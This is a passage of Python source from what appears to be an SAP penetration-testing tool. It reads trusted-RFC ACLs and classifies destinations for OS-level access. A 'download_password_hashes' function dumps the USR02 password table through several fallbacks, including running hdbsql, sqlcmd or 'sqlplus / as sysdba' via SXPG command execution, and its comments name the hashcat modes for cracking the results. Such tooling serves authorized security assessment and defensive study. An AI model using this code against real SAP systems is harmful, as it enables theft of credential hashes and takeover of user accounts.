    newer ones — RFCEQUSER / RFCUSER may be missing.  We probe column
    availability first so the read succeeds on either kernel; absent
    fields surface as '' in the returned dicts."""
    entries = []
    wanted = [
        "RFCSYSID", "RFCCLIENT", "RFCEQUSER",
        "RFCUSER", "RFCSNC", "RFCSAMEUSR",
    ]
    fields_to_read = _soap_existing_fields(
        soap_session, "RFCSYSACL", wanted)
    if not fields_to_read:
        # Defensive — table itself missing or no overlap; fall back
        # to just the SID so the caller still gets row count.
        fields_to_read = ["RFCSYSID"]
    r = soap_session.read_table(
        "RFCSYSACL", fields=fields_to_read, max_rows=200)
    if not r["ok"]:
        err = r["error"]
        if ("NOT_AUTHORIZED" in err or "TABLE_WITHOUT_DATA" in err
                or "TABLE_NOT_AVAILABLE" in err):
            print(f"[*] {node.sid}: RFCSYSACL not readable via SOAP "
                  f"(auth or empty)")
        else:
            print(f"[-] {node.sid}: Could not read RFCSYSACL via SOAP: "
                  f"{err[:80]}")
        return entries
    skipped = set(wanted) - set(fields_to_read)
    if skipped:
        print(f"[*] {node.sid}: RFCSYSACL on this kernel lacks "
              f"{sorted(skipped)} — those fields surface as empty")
    for row in r["rows"]:
        entry = {
            "rfcsysid":   (row.get("RFCSYSID", "") or "").strip(),
            "rfcclient":  (row.get("RFCCLIENT", "") or "").strip(),
            "rfcequser":  (row.get("RFCEQUSER", "") or "").strip(),
            "rfcuser":    (row.get("RFCUSER", "") or "").strip(),
            "rfcsnc":     (row.get("RFCSNC", "") or "").strip(),
            "rfcsameusr": (row.get("RFCSAMEUSR", "") or "").strip(),
        }
        if not entry["rfcsysid"]:
            continue
        entries.append(entry)
    if entries:
        eq_y = sum(1 for e in entries if e["rfcequser"] == "Y")
        print(f"[+] {node.sid}: RFCSYSACL has {len(entries)} trusted-"
              f"caller entries ({eq_y} with RFCEQUSER=Y) (via SOAP-RFC)")
    else:
        print(f"[*] {node.sid}: RFCSYSACL is empty — no inbound "
              f"trusted-RFC callers configured")
    return entries


def _rfcdes_is_trusted(rfctype: str, options: str) -> bool:
    """Return True iff this RFCDES row represents a *trusted* RFC.

    The canonical marker SAP writes into RFCOPTIONS when "Trust
    Relationship = Yes" is set in SM59 is the comma-separated token
    ``Q=Y`` (Type-3 only — for Type-G/H the ``Q=`` flag means TLS).
    The match is **case-sensitive**: lowercase ``q=`` is a different
    RFCOPTIONS parameter entirely and must NOT be treated as a trust
    marker. Operator-reported false positives where local /
    no-password destinations were getting flagged as trusted RFC
    were traced to a previous ``.upper()`` normalisation that
    collapsed both spellings into the same bucket.

    Absence of ``%_PWD`` is NOT a trust indicator: many local /
    internal destinations (e.g. NONE, BACK, "@local", file
    destinations) have no stored password and are not trusted at
    all.
    """
    if rfctype != "3":
        return False
    for part in (options or "").split(","):
        # Strict case-sensitive match — capital Q only.
        if part.strip() == "Q=Y":
            return True
    return False


# SAP Note 1177315 — ADS RFC destination test returns 403/404/405/500
# on SM59 CONNECTION_TEST.  Root cause: SM59 fires a GET, the ADS
# SOAP endpoint on AS Java only accepts POST.  Java kernel version
# determines which status code comes back:
#   NW 04 / 7.0 / 7.0.1        → 403 (Web Service Navigator auth)
#   NW 7.1 / 7.11              → 404
#   NW 7.20 / 7.30 / 7.31+     → 405 (Expected POST, got GET)
#   SAP Cloud Platform Forms   → 500
# All four are benign — ADS works.  The diagnostic marker for the
# 7.20+ case is the string "Expected request method POST. Found GET."
# or the class name WSAddressingException, both of which leak into
# the CONNECTION_ERROR_TEXT that SDF/RFC_CHECK / DEST_CHECK_CONNECTION
# surface.
_NOTE_1177315_STATUSES = {"403", "404", "405", "500"}
_NOTE_1177315_MARKERS = (
    "expected request method post",         # NW 7.20+ SOAP fault
    "com.sap.soa.wsr.030104",                # SOAP fault code
    "wsaddressingexception",                  # AS Java class name
)
_HTTP_STATUS_RE = None  # lazy-compiled below


def interpret_http_dest_test_result(conn, result: dict) -> None:
    """Post-process a Type G/H test result per SAP Note 1177315.

    Mutates ``result`` in place, and sets ``conn.note_1177315_hit`` /
    ``conn.http_status`` when the reinterpretation fired.  Safe to
    call on Type-3 results too — the classification gates on
    ``conn.conn_type`` and returns without touching anything for
    plain RFC destinations.

    Rules (applied to the merged ``logon_message`` + ``error`` text):
    1. Extract HTTP status if the message contains one — SM59 usually
       renders it as "HTTP Response 405" or "status code: 405".
    2. If the destination is ADS-shaped (conn.is_ads_dest) AND the
       status is in {403, 404, 405, 500} → ping_ok=True,
       note_1177315_hit=True.
    3. If the message body matches one of the Note's diagnostic
       markers ("Expected request method POST", the SOAP fault code)
       → same treatment, and additionally set is_ads_dest=True
       retroactively (the marker proves it).
    """
    if (conn.conn_type or "rfc") != "http":
        return

    global _HTTP_STATUS_RE
    if _HTTP_STATUS_RE is None:
        import re
        _HTTP_STATUS_RE = re.compile(
            r'\b(?:HTTP\s+response\s*[:\s]|status(?:\s+code)?[:\s])\s*'
            r'(\d{3})\b', re.I)

    text = " ".join(filter(None, (
        result.get("logon_message", ""),
        result.get("error", ""),
    ))).lower()
    if not text:
        return

    # Pull HTTP status if it's in the text.  Populate conn.http_status
    # regardless of whether Note 1177315 fires — the UI badge uses it.
    m = _HTTP_STATUS_RE.search(text)
    if m and not conn.http_status:
        try:
            conn.http_status = int(m.group(1))
        except ValueError:
            pass

    marker_hit = any(marker in text for marker in _NOTE_1177315_MARKERS)
    if marker_hit and not conn.is_ads_dest:
        # Marker is definitive — retroactively classify as ADS.
        conn.is_ads_dest = True

    if conn.is_ads_dest and (
            marker_hit
            or (m and m.group(1) in _NOTE_1177315_STATUSES)):
        result["ping_ok"] = True
        conn.note_1177315_hit = True
        # Preserve the original diagnostic in logon_message so the
        # operator can still see why we reinterpreted, but tag it.
        orig = result.get("logon_message", "")
        marker_note = ("HTTP {}".format(conn.http_status)
                       if conn.http_status else "SOAP fault")
        result["logon_message"] = (
            f"{orig}  [Note 1177315: {marker_note} on ADS "
            f"destination — target answered; use FP_PDF_TEST_00 "
            f"to verify functionally]"
        ).strip()


def _classify_type_g_target(conn: RFCConn) -> None:
    """Classify a Type-G / Type-H HTTP destination into the buckets
    that drive downstream routing:

    * os_access_type    — SAPControl / Host Agent + <sid>adm heuristic
    * is_ads_dest       — Adobe Document Services (Note 1177315)
    * is_btp_dest       — target host matches BTP domain suffixes

    Reads conn.http_url, conn.rfc_user, conn.destination_name.
    """
    import re
    from urllib.parse import urlparse

    url = conn.http_url or ""
    if not url:
        return
    try:
        parts = urlparse(url)
    except Exception:
        return
    host = (parts.hostname or "").lower()
    port = parts.port or 0
    path = (parts.path or "").lower()
    user = (conn.rfc_user or "").strip()
    dest = (conn.destination_name or "").strip()

    # --- BTP target detection (target host is the classifier) ---------
    # Public BTP domains — hostnames that unambiguously identify a
    # tenant of SAP Business Technology Platform.  Cover the -com and
    # -cn (Alibaba region) variants, plus the newer .cloud.sap TLD.
    _BTP_SUFFIXES = (
        ".hana.ondemand.com",
        ".hana.ondemand.cn",
        ".cfapps.eu10.hana.ondemand.com",
        ".cfapps.us10.hana.ondemand.com",
        ".hana.ondemand.sap",
        ".cloud.sap",
        ".authentication.sap.hana.ondemand.com",
    )
    if any(host.endswith(sfx) for sfx in _BTP_SUFFIXES):
        conn.is_btp_dest = True
        conn.http_target_platform = (conn.http_target_platform
                                       or "BTP")

    # --- ADS (Adobe Document Services) detection ----------------------
    # Path or destination name gives it away.  Note 1177315 applies:
    # SM59 tests get 403/404/405/500 depending on Java kernel — all
    # benign, ADS itself works.
    if (re.search(r"/adobedocumentservices(sec)?/config",
                    path, re.I)
            or re.match(r"^ADS(_HTTPS?)?$", dest, re.I)
            or re.match(r"^FP_.*", dest, re.I)):
        conn.is_ads_dest = True
        # Java stack is the only place ADS runs.
        conn.http_target_platform = (conn.http_target_platform
                                       or "JAVA")

    # --- SAPControl / Host Agent + <sid>adm detection -----------------
    # Path matches: /SAPControl.CGI, /SAPHostControl.CGI, and the
    # underlying WSDL discovery endpoints.  Port matches: SAPControl
    # HTTP=5NN13, HTTPS=5NN14; Host Agent HTTP=1128, HTTPS=1129.
    # Real-world RFCDES rows often omit the M=<path> entirely (SAP
    # kernel supplies the default at runtime), so the URL parses to
    # scheme://host:port with an empty path — path-based detection
    # would miss those.  Classify as SAPControl when EITHER the path
    # signal is present OR the port is unambiguous SAPControl AND
    # the path doesn't clearly point somewhere else (empty, "/",
    # or ends in ".cgi").
    is_sapcontrol_path = ("/sapcontrol.cgi" in path
                          or "/sapcontrol/wsdl" in path)
    is_hostagent_path = ("/saphostcontrol.cgi" in path
                          or "/saphostagent/wsdl" in path)
    port_is_sapcontrol = (
        50000 <= port <= 59999 and port % 100 in (13, 14)
    )
    port_is_hostagent = port in (1128, 1129)
    path_is_unspecific = (
        not path or path == "/" or path.endswith(".cgi")
    )

    # <sid>adm user pattern.  Case-insensitive on Unix (sj1adm),
    # Windows equivalent SAPService<SID>, and the multi-SID sapadm
    # for the Host Agent.  Anchored so we don't false-positive on
    # user names like "MYCOMPANY_ADM".
    is_sidadm_user = bool(
        re.match(r"^[A-Za-z0-9]{3}adm$", user)
        or re.match(r"^SAPService[A-Z0-9]{3}$", user)
    )
    is_sapadm_user = user.lower() == "sapadm"

    if is_hostagent_path or (port_is_hostagent and path_is_unspecific):
        conn.os_access_type = (
            "hostagent_sapadm" if is_sapadm_user
            else "hostagent_generic"
        )
    elif is_sapcontrol_path or (port_is_sapcontrol and path_is_unspecific):
        conn.os_access_type = (
            "sapcontrol_sidadm" if is_sidadm_user
            else "sapcontrol_generic"
        )


def _build_rfcdes_conn(node: SAPNode, dest_name: str,
                        rfctype: str, options: str) -> RFCConn:
    """Build an RFCConn from one RFCDES row, dispatching to the
    Type-3 or HTTP options parser based on ``rfctype``."""
    conn_obj = RFCConn(
        source_sid=node.sid,
        source_host=node.hostname or node.ip,
        destination_name=dest_name,
        rfc_type=(rfctype or "").strip().upper()[:1],
    )
    if rfctype in ("G", "H"):
        _parse_rfcdes_http_options(conn_obj, options)
        _classify_type_g_target(conn_obj)
    else:
        _parse_rfcdes_options(conn_obj, options)
    return conn_obj


# ---------------------------------------------------------------------------
# Read table data
# ---------------------------------------------------------------------------

def get_table_columns(node: SAPNode, table_name: str,
                       creds: Credentials = None) -> list:
    """Return the full list of column names on `table_name` via
    DDIF_FIELDINFO_GET.  Unlike RFC_READ_TABLE — which silently
    drops trailing columns when the row is wider than its 512-byte
    work area — DDIF reads the dictionary metadata directly and is
    independent of row width.  Returns ``[]`` on any failure
    (auth missing, FM unavailable, etc.) so the caller can decide
    whether to fall back to a heuristic read."""
    cols = []
    try:
        with _get_connection(node, creds) as conn:
            res = conn.call("DDIF_FIELDINFO_GET",
                             TABNAME=table_name)
            for row in (res.get("DFIES_TAB", []) or []):
                name = (row.get("FIELDNAME") or "").strip()
                if name and not name.startswith(".INCLUDE"):
                    cols.append(name)
    except Exception as e:
        from sapmap_errors import format_rfc_exception
        logger.debug(f"DDIF_FIELDINFO_GET on {table_name}@{node.sid} "
                     f"failed: {format_rfc_exception(e)}")
        print(f"[-] {node.sid}: DDIF_FIELDINFO_GET({table_name}) "
              f"failed — falling back to RFC_READ_TABLE for "
              f"column discovery")
    return cols


def read_table(node: SAPNode, table_name: str, fields: list = None,
               where: str = "", max_rows: int = 500,
               creds: Credentials = None,
               long_strings: bool = False,
               quiet: bool = False) -> list:
    """Read data from an SAP table via RFC_READ_TABLE.

    Args:
        table_name: SAP table name (e.g., "USR02", "T000")
        fields: list of field names to retrieve
        where: WHERE clause (e.g., "BNAME = 'DDIC'")
        max_rows: maximum rows to return
        long_strings: when True, set USE_ET_DATA_4_RETURN='X' on the
            RFC_READ_TABLE call so the kernel returns rows in the
            ET_DATA table whose WA is an unbounded STRING — bypasses
            the standard 512-byte WA limit AND lets the kernel
            include ABAP STRING / RAWSTRING / XSTRING columns that
            it normally drops from DATA.  Newer S/4 kernels ship
            with this; older ones ignore the flag and use DATA.
        quiet: when True, suppress the "Could not read <table>" console
            line on failure.  The error still goes to logger.error for
            diagnostics.  Used by callers that probe table existence
            speculatively (e.g. capability-analyser row-count cache)
            and handle the failure themselves.

    Returns:
        list of dicts with field values
    """
    rows = []

    try:
        with _get_connection(node, creds) as conn:
            params = {
                "QUERY_TABLE": table_name,
                "DELIMITER": "|",
                "ROWCOUNT": max_rows,
            }
            if fields:
                params["FIELDS"] = [{"FIELDNAME": f} for f in fields]
            if where:
                # Split WHERE into ≤72-char rows (SAP OPTIONS row width).
                # Naive [::72] slicing breaks tokens in half — the ABAP
                # parser then sees `AGR_NAME = 'SAP_BC_USER_A DMIN'`
                # and raises OPTION_NOT_VALID / "A Boolean expression …"
                # (surfaced by capability-analyser reads of AGR_1251 with
                # 8+ role names OR-joined).  Split at whitespace inside
                # the 72-char window instead so every row ends on a
                # token boundary.  Degenerate case (single token > 72
                # chars) falls back to hard split so we still make
                # forward progress.
                options = []
                _rest = where
                while _rest:
                    if len(_rest) <= 72:
                        options.append({"TEXT": _rest})
                        break
                    # Prefer a whitespace break within the 72-char window
                    split_at = _rest.rfind(" ", 0, 72)
                    if split_at <= 0:
                        # No whitespace to split on — hard-cut at 72
                        split_at = 72
                    options.append({"TEXT": _rest[:split_at]})
                    _rest = _rest[split_at:].lstrip()
                params["OPTIONS"] = options
            if long_strings:
                params["USE_ET_DATA_4_RETURN"] = "X"

            result = conn.call(RFC_READ_TABLE, **params)

            # Parse field metadata.
            #
            # NB: when USE_ET_DATA_4_RETURN='X' is set, some S/4 kernels
            # populate ET_DATA but leave the FIELDS table EMPTY (the
            # metadata is normally synthesised for DATA, not ET_DATA).
            # Parsing the WA without column names produces a list of
            # empty dicts — visible to callers as "rows exist but every
            # BNAME / EXTID / TYPE is missing".  Recover by using our
            # REQUESTED ``fields`` as the column ordering — the kernel
            # honours the requested order in the WA on every version
            # we've seen.
            field_meta = result.get("FIELDS", [])
            field_names = [f.get("FIELDNAME", "").strip() for f in field_meta]
            field_offsets = [(int(f.get("OFFSET", 0)), int(f.get("LENGTH", 0)))
                            for f in field_meta]
            if not field_names and fields:
                field_names = list(fields)
                field_offsets = [(0, 0)] * len(field_names)

            # ET_DATA wins when populated — its WA is STRING-typed so
            # it carries values RFC_READ_TABLE's standard 512-byte WA
            # would have truncated/omitted.  Falls through to DATA on
            # kernels that don't honour USE_ET_DATA_4_RETURN.
            data = result.get("ET_DATA") or result.get("DATA") or []
            # Shape diagnostic: dump the first row's keys when the
            # shape looks unfamiliar so an operator can report a new
            # ET_DATA variant without instrumenting live calls.  Known
            # shapes (WA/LINE delimited, typed-struct keyed by column)
            # stay silent to keep the console readable on normal reads.
            if long_strings and data:
                first = data[0] if isinstance(data[0], dict) else {}
                shape_keys_upper = {k.upper() for k in (first.keys() or ())
                                    if isinstance(k, str)}
                _known = ("WA", "LINE") + tuple((f or "").upper()
                                                 for f in (field_names or ()))
                if shape_keys_upper and not (shape_keys_upper
                                              & set(_known)):
                    print(f"[*] {node.sid}: {table_name} ET_DATA shape — "
                          f"{len(data)} row(s); row[0] keys: "
                          f"{sorted(first.keys())}; "
                          f"field_names: {field_names}")

            # Three ET_DATA shapes seen in the wild:
            #   1. {"WA": "val1|val2|val3"} — standard delimited (older
            #      kernels and DATA fallback).
            #   2. {"LINE": "val1|val2|val3"} — kernel 916 et al. return
            #      ET_DATA with the STRING column named LINE instead of
            #      WA (the ABAP line type is a STRING, and the
            #      component name mirrors it).  Issue #343: USR02 reads
            #      on S/4 kernel 916 use this shape, and the previous
            #      WA-only parser silently produced empty row dicts.
            #   3. {"CLIENT_UUID": "AABB", "CLIENT_ID": "cid", …}
            #      — typed-struct rows keyed by column name.  Some S/4
            #      patches return this when USE_ET_DATA_4_RETURN='X'.
            #      Key casing varies: uppercase (most kernels), lower
            #      (some pyrfc bindings), and PascalCase (rare).  Match
            #      case-insensitively so we don't silently emit empty
            #      row dicts when the kernel is being fancy.
            def _typed_struct_lookup(row_keys_lc, row, fname):
                k = row_keys_lc.get(fname.upper())
                if k is None:
                    return None
                return row.get(k)

            for row in data:
                if not isinstance(row, dict):
                    continue
                wa = (row.get("WA", "") or row.get("Wa", "")
                      or row.get("wa", "")
                      or row.get("LINE", "") or row.get("Line", "")
                      or row.get("line", ""))
                row_keys_lc = {k.upper(): k for k in row.keys()
                                if isinstance(k, str)}
                # Detect typed-struct rows: any of our requested fields
                # appears as a row key (case-insensitive).
                typed_match = any(fn.upper() in row_keys_lc
                                   for fn in field_names)
                if typed_match and (not wa or "|" not in wa):
                    row_dict = {}
                    for fname in field_names:
                        v = _typed_struct_lookup(row_keys_lc, row, fname)
                        if v is None:
                            v = ""
                        row_dict[fname] = (v.strip() if isinstance(v, str)
                                            else v)
                    rows.append(row_dict)
                    continue
                parts = wa.split("|")
                row_dict = {}
                for i, fname in enumerate(field_names):
                    if i < len(parts):
                        row_dict[fname] = parts[i].strip()
                    else:
                        row_dict[fname] = ""
                rows.append(row_dict)

            # Sanity check — if EVERY parsed row has all-empty values
            # for the requested fields, our parser missed the schema.
            # Print a loud diagnostic so the operator can capture the
            # raw ET_DATA shape and report it.  We do NOT retry
            # automatically here (the caller should — e.g.
            # download_usrextid has a long_strings → MANDT/BNAME-only
            # fallback that survives this).
            if long_strings and rows and fields and all(
                    not any((r.get(f) or "").strip() for f in fields)
                    for r in rows):
                from sapmap_errors import format_rfc_exception  # noqa
                logger.error(
                    f"{table_name}@{node.sid}: long_strings parse "
                    f"produced empty rows — ET_DATA shape did not "
                    f"match either delimited-WA or typed-struct form.")
                if not quiet:
                    print(f"[!] {node.sid}: {table_name} long_strings "
                          f"parse produced empty rows.  Raw ET_DATA "
                          f"row[0] = {data[0]!r}.")

    except Exception as e:
        from sapmap_errors import format_rfc_exception
        detail = format_rfc_exception(e)
        # Issue #343: RFC_READ_TABLE raises DATA_BUFFER_EXCEEDED when the
        # per-row serialised width (sum of requested CHAR/NUMC widths +
        # 2 * RAW widths for hex conversion + delimiters) exceeds the
        # kernel's 512-byte WA buffer.  Modern S/4 kernels accept
        # USE_ET_DATA_4_RETURN='X' to return rows via the ET_DATA table
        # whose WA is an unbounded STRING — so retry transparently
        # before giving up, as long as the caller didn't already try.
        if not long_strings and "DATA_BUFFER_EXCEEDED" in detail:
            if not quiet:
                print(f"[*] {node.sid}: {table_name} hit "
                      f"DATA_BUFFER_EXCEEDED — retrying with "
                      f"USE_ET_DATA_4_RETURN (unbounded STRING WA)...")
            return read_table(node, table_name, fields=fields,
                              where=where, max_rows=max_rows,
                              creds=creds, long_strings=True,
                              quiet=quiet)
        logger.error(f"Table read failed for {table_name}@{node.sid}: {detail}")
        if not quiet:
            if _is_wsrfc_ucon_error(detail):
                print(f"[*] {node.sid}: {table_name} unavailable "
                      f"(wsRFC UCON)")
            else:
                print(f"[-] {node.sid}: Could not read {table_name}: "
                      f"{detail}")

    return rows


# ---------------------------------------------------------------------------
# Download password hashes
# ---------------------------------------------------------------------------

def download_password_hashes(node: SAPNode,
                             creds: Credentials = None) -> list:
    """Download password hashes from USR02 table.

    Tries two methods in order:
      1. SXPG database CLI (hdbsql/sqlcli/sqlcmd/sqlplus) — returns FULL hashes
         with BINTOHEX/RAWTOHEX encoding (no truncation)
      2. RFC_READ_TABLE with USE_ET_DATA_4_RETURN — returns FULL hashes on
         modern S/4 kernels (ET_DATA WA is STRING, no truncation).  Falls
         back to classic DATA on older kernels, which truncate BCODE/PASSCODE
         to half-width (still crackable via hashcat modes 7701 / 7801).

    Returns list of dicts with fields: MANDT, BNAME, BCODE, PASSCODE,
    PWDSALTEDHASH, CODVN, USTYP, UFLAG, hash_quality ("full" or "half").

    PWDSALTEDHASH is always full (VARCHAR, no truncation issue).
    """
    print(f"[*] {node.sid}: Downloading password hashes...")

    # --- Method 1: Direct DB query via SXPG (full hashes) ---
    rows = _download_hashes_via_sxpg(node, creds)
    if rows:
        print(f"[+] {node.sid}: Downloaded {len(rows)} FULL password hashes "
              f"via database CLI")
        return rows

    # --- Method 2: RFC_READ_TABLE with USE_ET_DATA_4_RETURN ---
    # Issue #343: USR02 trips DATA_BUFFER_EXCEEDED on strict kernels (row
    # width = 3+12+16+40+255+1+1+2 + delimiters > 512-byte WA buffer when
    # BCODE/PASSCODE serialise as full RAW→hex), and even when the call
    # succeeds the kernel silently truncates RAW fields to half-width on
    # return.  USE_ET_DATA_4_RETURN='X' routes rows through ET_DATA whose
    # WA is STRING (unbounded), which both bypasses the buffer limit AND
    # preserves full BCODE (16 hex chars) / PASSCODE (40 hex chars).
    print(f"[*] {node.sid}: Falling back to RFC_READ_TABLE "
          f"(long-strings mode — full hashes)...")
    fields = ["MANDT", "BNAME", "BCODE", "PASSCODE", "PWDSALTEDHASH",
              "CODVN", "USTYP", "UFLAG"]
    rows = read_table(node, "USR02", fields=fields, creds=creds,
                      max_rows=9999, long_strings=True)
    if rows:
        # On a modern kernel the ET_DATA path delivers RAW columns in
        # FULL (16-char BCODE, 40-char PASSCODE).  An older kernel that
        # ignores USE_ET_DATA_4_RETURN falls through to DATA and gives
        # half-width RAWs — distinguish the two by column width so the
        # cracker picks the right hashcat mode.
        sample_bcode = next((r.get("BCODE", "") or "" for r in rows), "")
        quality = "full" if len(sample_bcode) >= 16 else "half"
        for r in rows:
            r["hash_quality"] = quality
        note = ("full hashes — BCODE/PASSCODE preserved via ET_DATA"
                if quality == "full"
                else "half hashes — kernel did not honour "
                     "USE_ET_DATA_4_RETURN")
        print(f"[+] {node.sid}: Downloaded {len(rows)} password hashes "
              f"({note})")
        return rows

    # --- Method 3: RFC_READ_TABLE without RAW fields (PWDSALTEDHASH only) ---
    # Wide reads on USR02 sometimes fail because the WA buffer is too narrow
    # for the binary BCODE+PASSCODE columns, or because S_TABU_NAM auth on
    # USR02 is restricted but PWDSALTEDHASH is exposed via standard tables
    # views.  Re-try with just the CHAR/VARCHAR fields — PWDSALTEDHASH is
    # the modern iSSHA-1 / PBKDF2-SHA1 hash (hashcat mode 10300) and is
    # full-length VARCHAR, never truncated.
    print(f"[*] {node.sid}: Retrying without RAW fields "
          f"(PWDSALTEDHASH only — hashcat 10300)...")
    safe_fields = ["MANDT", "BNAME", "PWDSALTEDHASH", "CODVN", "USTYP", "UFLAG"]
    rows = read_table(node, "USR02", fields=safe_fields, creds=creds,
                      max_rows=9999)
    if rows:
        # Mark BCODE/PASSCODE as empty so downstream cracker logic knows
        # they're not available; keep hash_quality "full" because
        # PWDSALTEDHASH itself is never truncated.
        for r in rows:
            r["BCODE"] = ""
            r["PASSCODE"] = ""
            r["hash_quality"] = "issha_only"
        with_hash = sum(1 for r in rows if r.get("PWDSALTEDHASH"))
        print(f"[+] {node.sid}: Downloaded {len(rows)} user(s); "
              f"{with_hash} have PWDSALTEDHASH (mode 10300)")
        return rows

    # --- Method 4: legacy USR02 (no PWDSALTEDHASH) ---
    # PWDSALTEDHASH was added in SAP_BASIS 6.40 SP4 (~2005).  Older Oracle
    # SAP installations only have BCODE (8-byte MD5) and PASSCODE (40-byte
    # SHA-1), so requesting PWDSALTEDHASH raises FIELD_NOT_VALID.  Drop
    # the modern field and read the legacy ones directly.  RFC_READ_TABLE
    # will truncate BCODE/PASSCODE to ~8 hex chars (half hashes), still
    # crackable via hashcat modes 7701 / 7801.
    print(f"[*] {node.sid}: Retrying legacy USR02 layout "
          f"(BCODE/PASSCODE only, no PWDSALTEDHASH)...")
    legacy_fields = ["MANDT", "BNAME", "BCODE", "PASSCODE",
                     "CODVN", "USTYP", "UFLAG"]
    rows = read_table(node, "USR02", fields=legacy_fields, creds=creds,
                      max_rows=9999)
    if rows:
        for r in rows:
            r["PWDSALTEDHASH"] = ""
            r["hash_quality"] = "half"
        bcode_count = sum(1 for r in rows if r.get("BCODE"))
        pass_count = sum(1 for r in rows if r.get("PASSCODE"))
        print(f"[+] {node.sid}: Downloaded {len(rows)} user(s) — "
              f"{bcode_count} BCODE, {pass_count} PASSCODE "
              f"(half hashes — legacy basis, no PWDSALTEDHASH on this release)")
        return rows

    # --- Method 5: bare-minimum user list (no hashes) ---
    # If even the legacy field set fails, the user is likely missing
    # S_TABU_DIS / S_TABU_NAM authorisation on USR02.  Drop to the bare
    # minimum — just the MANDT/BNAME/USTYP triple is usually authorised
    # via S_USER_GRP and gives the operator at least a user inventory.
    print(f"[*] {node.sid}: Last resort: reading user list only "
          f"(MANDT/BNAME/USTYP)...")
    minimal = read_table(node, "USR02",
                          fields=["MANDT", "BNAME", "USTYP"],
                          creds=creds, max_rows=9999)
    if minimal:
        print(f"[!] {node.sid}: Recovered {len(minimal)} user name(s) "
              f"but NO HASHES — check S_TABU_NAM auth on USR02")
    else:
        print(f"[-] {node.sid}: No password hashes retrieved")
    return []


def _download_hashes_via_sxpg(node: SAPNode,
                               creds: Credentials = None) -> list | None:
    """Download FULL password hashes via direct DB query through SXPG.

    Uses execute_local_command() to run the database CLI and query USR02
    with BINTOHEX/RAWTOHEX to get un-truncated binary hash fields.

    The SXPG LOG MESSAGE field truncates at ~128 chars per line, so we
    run separate queries for each field and merge by row index.

    Returns list of dicts, or None if SXPG/DB query is not available.
    """
    db_type = (node.db_type or "").upper()
    if not db_type:
        return None

    chunk = 120  # max hex chars per SXPG output line

    # cat: SQL string-concatenation operator (|| for ANSI DBs, + for MSSQL)
    cat = "||"

    if db_type in ("HDB", "HANA"):
        tbl = "USR02"
        hex_fn_bcode = "BINTOHEX(BCODE)"
        hex_fn_passcode = "BINTOHEX(PASSCODE)"
        sub_fn = "SUBSTR"
        def run_q(sql):
            return execute_local_command(node, "hdbsql",
                                         f"-U DEFAULT -x {sql}", creds)
    elif db_type in ("ADA", "MAXDB", "ADABAS"):
        tbl = "USR02"
        hex_fn_bcode = "RAWTOHEX(BCODE)"
        hex_fn_passcode = "RAWTOHEX(PASSCODE)"
        sub_fn = "SUBSTR"
        def run_q(sql):
            return execute_local_command(node, "sqlcli",
                                         f"-U DEFAULT {sql}", creds)
    elif db_type == "MSS":
        sid = node.sid
        # Database name stays uppercase (USE TWT); schema owner is lowercase
        # (twt.USR02) because SAP MSSQL uses case-sensitive collation and the
        # dbs/mss/schema profile parameter is always lowercase.
        tbl = f"[{sid.upper()}].[{sid.lower()}].[USR02]"
        hex_fn_bcode = "CONVERT(VARCHAR(100),BCODE,2)"
        hex_fn_passcode = "CONVERT(VARCHAR(100),PASSCODE,2)"
        sub_fn = "SUBSTRING"
        # MSSQL uses named instance .\<SID>_DB; TCP/1433 is typically disabled.
        _mss_server = f".\\{sid.upper()}_DB"
        cat = "+"   # MSSQL uses + for string concatenation, not ||
        def run_q(sql):
            # Double-quote the SQL so sqlcmd -Q receives it as a single argument.
            # Without quotes, sqlcmd -Q only gets the first whitespace-delimited
            # token (e.g. "SELECT") and the rest of the query is silently discarded.
            return execute_local_command(node, "sqlcmd",
                                         f'-S {_mss_server} -h -1 -W -Q "{sql}"', creds)
    elif db_type in ("ORA", "ORACLE"):
        tbl = "SAPSR3.USR02"
        hex_fn_bcode = "RAWTOHEX(BCODE)"
        hex_fn_passcode = "RAWTOHEX(PASSCODE)"
        sub_fn = "SUBSTR"
        def run_q(sql):
            return execute_local_command(node, "sqlplus",
                                         f"-S / as sysdba @/dev/stdin <<< {sql}", creds)
    else:
        return None

    print(f"[*] {node.sid}: Querying USR02 via SXPG ({db_type} CLI) "
          f"for full hashes...")

    # Query 1: MANDT, BNAME, CODVN, USTYP, UFLAG, PWDSALTEDHASH (all CHAR fields)
    # Uses db-specific concatenation operator (|| for ANSI, + for MSSQL)
    r_meta = run_q(
        f"SELECT MANDT{cat}'~~~'{cat}BNAME{cat}'~~~'{cat}CODVN{cat}'~~~'{cat}USTYP"
        f"{cat}'~~~'{cat}UFLAG{cat}'~~~'{cat}PWDSALTEDHASH FROM {tbl}")

    if not r_meta.get("success"):
        print(f"[-] {node.sid}: SXPG USR02 meta query failed: "
              f"{r_meta.get('error', '')}")
        return None

    # Query 2: BCODE hex (may need 2 chunks for 80 hex chars)
    r_bcode = run_q(f"SELECT {hex_fn_bcode} FROM {tbl}")

    # Query 3: PASSCODE hex
    r_passcode = run_q(f"SELECT {hex_fn_passcode} FROM {tbl}")

    # Parse output lines
    def _clean(result):
        lines = []
        for line in result.get("output", []):
            clean = line.strip().strip('"').strip("'")
            if clean.startswith("|") and clean.endswith("|"):
                clean = clean[1:-1].strip()
            elif clean.startswith("|"):
                clean = clean[1:].strip()
            if not clean or clean.startswith("---") or clean.startswith("==="):
                continue
            up = clean.upper()
            if up.startswith(("MANDT", "BINTOHEX", "RAWTOHEX", "CONVERT",
                              "SUBSTR", "EXPRESSION", "BCODE", "PASSCODE")):
                continue
            if clean.startswith("*") or "rows selected" in clean.lower():
                continue
            lines.append(clean)
        return lines

    meta_lines = _clean(r_meta)
    bcode_lines = _clean(r_bcode) if r_bcode.get("success") else []
    passcode_lines = _clean(r_passcode) if r_passcode.get("success") else []

    if not meta_lines:
        print(f"[-] {node.sid}: SXPG USR02 query returned no data")
        return None

    rows = []
    for i, meta in enumerate(meta_lines):
        parts = meta.split("~~~")
        if len(parts) < 5:
            continue
        row = {
            "MANDT": parts[0].strip(),
            "BNAME": parts[1].strip(),
            "CODVN": parts[2].strip(),
            "USTYP": parts[3].strip(),
            "UFLAG": parts[4].strip(),
            "PWDSALTEDHASH": parts[5].strip() if len(parts) > 5 else "",
            "BCODE": bcode_lines[i].strip().upper() if i < len(bcode_lines) else "",
            "PASSCODE": passcode_lines[i].strip().upper() if i < len(passcode_lines) else "",
            "hash_quality": "full",
        }
        rows.append(row)

    return rows if rows else None


# ---------------------------------------------------------------------------
# External-ID mapping (USREXTID) — the on-prem side of principal propagation
# ---------------------------------------------------------------------------

def download_usrextid(node: SAPNode, creds: Credentials = None,
                       max_rows: int = 9999) -> list:
    """Read USREXTID — the table that maps incoming X.509 cert subjects
